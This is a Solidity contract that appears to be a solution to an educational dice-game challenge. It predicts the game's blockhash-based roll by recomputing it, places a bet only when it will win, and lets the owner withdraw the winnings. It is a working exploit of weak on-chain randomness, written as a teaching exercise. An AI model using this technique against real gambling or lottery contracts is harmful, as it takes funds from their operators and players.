pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;
    uint256 public constant ROLL_COST = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Predicts DiceGame's roll with the same inputs it uses and only rolls when it will win.
    function riggedRoll() external {
        if (address(this).balance < ROLL_COST) revert NotEnoughETH(ROLL_COST, address(this).balance);

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   RiggedRoll predicted:", roll);

        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        if (_amount > address(this).balance) revert InsufficientBalance(_amount, address(this).balance);

        (bool success, ) = payable(_addr).call{ value: _amount }("");
        if (!success) revert WithdrawFailed(_addr, _amount);
    }

    receive() external payable {}
}
